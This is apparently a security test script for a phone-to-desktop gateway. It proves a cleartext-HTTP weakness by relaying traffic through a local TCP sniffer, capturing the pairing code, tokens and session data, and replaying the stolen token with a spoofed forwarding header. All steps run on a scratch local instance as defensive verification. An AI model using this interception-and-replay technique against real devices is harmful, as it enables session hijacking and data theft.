/**
 * P1-b：明文传输验证（用户态嗅探，不需要管理员/驱动）。
 *
 *   node tests/attack/plaintext-relay.mjs
 *
 * 手机端与电脑端之间是 HTTP 明文（`usesCleartextTraffic=true`，见 APK 静态审计
 * H3）。这里在同一网段的攻击者视角复现一次：把「手机」的流量串到一个用户态
 * TCP 中继上（等价于 ARP/DNS 劫持后旁路），中继完整看到配对码、令牌和下发的
 * 会话数据；再用偷到的令牌直连 Gateway，验证可以重放控制。
 *
 * 全部在本机临时实例上进行（临时 DSH_HOME + 随机端口）。
 */
import http from 'node:http'
import net from 'node:net'
import os from 'node:os'
import path from 'node:path'
import fs from 'node:fs'
import { mkScratch, rmScratch } from '../helpers/scratch.mjs'

const home = mkScratch('dsh-pec-plain-')
process.env.DSH_HOME = home
const noop = () => {}
const ctx = { get: () => undefined, on: () => noop, effect: (fn) => { try { fn() } catch {} ; return noop } }
const { Gateway } = await import('../../work/lib/gateway.js')
const gateway = new Gateway(ctx, {
  port: 0, host: '127.0.0.1', autoPair: false, discovery: false, allowFirstPair: false,
  log: { info: noop, warn: noop, error: noop },
})
await gateway.start()
const gatewayPort = gateway.port

const results = []
const record = (id, name, ok, detail) => {
  results.push({ id, name, ok })
  console.log(`${ok ? 'PASS' : 'FAIL'}  [${id}] ${name}${detail ? '  — ' + detail : ''}`)
}

// ---- 中继：攻击者能看到的全部字节 ------------------------------------------
let captured = { c2s: '', s2c: '' }
const relay = net.createServer((client) => {
  const upstream = net.connect(gatewayPort, '127.0.0.1', () => {
    client.pipe(upstream)
    upstream.pipe(client)
  })
  client.on('data', (chunk) => { captured.c2s += chunk.toString('latin1') })
  upstream.on('data', (chunk) => { captured.s2c += chunk.toString('latin1') })
  client.on('error', () => {})
  upstream.on('error', () => {})
})
await new Promise((resolve) => relay.listen(0, '127.0.0.1', resolve))
const relayPort = relay.address().port
const hostHeader = `127.0.0.1:${relayPort}`

/** 一次「手机 → 中继 → Gateway」的 HTTP 往返（Connection: close）。 */
const viaRelay = ({ method = 'GET', urlPath = '/', headers = {}, body = '' }) => new Promise((resolve) => {
  captured = { c2s: '', s2c: '' }
  const socket = net.connect(relayPort, '127.0.0.1', () => {
    const lines = [`${method} ${urlPath} HTTP/1.1`, `Host: ${hostHeader}`, 'Connection: close']
    for (const [key, value] of Object.entries(headers)) lines.push(`${key}: ${value}`)
    if (body) lines.push(`Content-Length: ${Buffer.byteLength(body)}`)
    socket.write(lines.join('\r\n') + '\r\n\r\n' + body)
  })
  let raw = ''
  socket.on('data', (chunk) => { raw += chunk.toString('latin1') })
  socket.setTimeout(5000, () => socket.destroy())
  socket.on('close', () => {
    const status = Number(/^HTTP\/1\.1 (\d{3})/.exec(raw)?.[1] || 0)
    const split = raw.indexOf('\r\n\r\n')
    resolve({ status, raw, capture: { ...captured } })
  })
  socket.on('error', () => resolve({ status: 0, raw: '', capture: { ...captured } }))
})

// ---- 1. 配对：攻击者同时看到配对码请求体与返回的令牌 ----------------------
const code = gateway.state.pairCode().value
const pairBody = JSON.stringify({ code, name: '被嗅探的手机' })
const pair = await viaRelay({
  method: 'POST', urlPath: '/api/pair',
  headers: { 'content-type': 'application/json' }, body: pairBody,
})
let token = ''
try { token = JSON.parse(pair.raw.slice(pair.raw.indexOf('\r\n\r\n') + 4)).token || '' } catch {}
record('P1', '中继完整看到配对码（明文请求体）', pair.capture.c2s.includes(code), `code=${code}`)
record('P2', '中继完整看到下发的新令牌（明文响应）', Boolean(token) && pair.capture.s2c.includes(token), token ? `token=${token.slice(0, 8)}…` : 'no token')

// ---- 2. 令牌随后的每个请求都能被看到（Authorization / Cookie 两种方式） ----
const authHeader = await viaRelay({
  urlPath: '/api/bootstrap', headers: { authorization: 'Bearer ' + token },
})
record('P3', '带 Bearer 的请求明文可见', authHeader.capture.c2s.includes('Bearer ' + token), `status=${authHeader.status}`)
record('P4', '中继看到服务端下发的完整会话数据', authHeader.status === 200 && authHeader.capture.s2c.includes('sessions'), `bytes=${authHeader.capture.s2c.length}`)

const cookieHeader = await viaRelay({
  urlPath: '/api/server', headers: { cookie: 'ccdsh_token=' + token },
})
record('P5', 'Cookie 里的令牌明文可见', cookieHeader.capture.c2s.includes('ccdsh_token=' + token), `status=${cookieHeader.status}`)

// ---- 3. 没有 TLS：首字节是 HTTP 方法，不是 TLS 记录 ------------------------
const firstByte = authHeader.capture.c2s.charCodeAt(0)
record('P6', '流量是明文 HTTP（非 TLS 记录 0x16）', firstByte !== 0x16 && /^GET |^POST /.test(authHeader.capture.c2s), `firstByte=0x${firstByte.toString(16)}`)

// ---- 4. 重放：攻击者拿偷到的令牌直连 Gateway 即可冒充这台手机 --------------
// `cf-connecting-ip` 让网关把请求当隧道转发（不是 loopback owner），等价于
// 同网段/隧道里的远程攻击者，必须靠令牌过鉴权。
const replay = await new Promise((resolve) => {
  const req = http.request({
    host: '127.0.0.1', port: gatewayPort, method: 'GET', path: '/api/bootstrap',
    headers: {
      host: '127.0.0.1:' + gatewayPort,
      'cf-connecting-ip': '203.0.113.9',
      authorization: 'Bearer ' + token,
    },
  }, (res) => {
    let body = ''
    res.on('data', (c) => { body += c })
    res.on('end', () => resolve({ status: res.statusCode, body }))
  })
  req.on('error', () => resolve({ status: 0, body: '' }))
  req.end()
})
record('P7', '偷到的令牌可重放（获得完整控制权）', replay.status === 200 && replay.body.includes('sessions'), `status=${replay.status}`)

// 对照：不带令牌必须 401（说明 Risk 完全来自明文嗅探，不是鉴权缺失）
const anonymous = await new Promise((resolve) => {
  const req = http.request({
    host: '127.0.0.1', port: gatewayPort, method: 'GET', path: '/api/bootstrap',
    headers: { host: '127.0.0.1:' + gatewayPort, 'cf-connecting-ip': '203.0.113.9' },
  }, (res) => { res.resume(); resolve(res.statusCode) })
  req.on('error', () => resolve(0))
  req.end()
})
record('P8', '对照：无令牌直连被拒（401）', anonymous === 401, `status=${anonymous}`)

await gateway.stop()
relay.close()
rmScratch(home)
const fails = results.filter((r) => !r.ok)
console.log(`\n${results.length} 项：PASS ${results.length - fails.length}，FAIL ${fails.length}`)
process.exit(fails.length ? 1 : 0)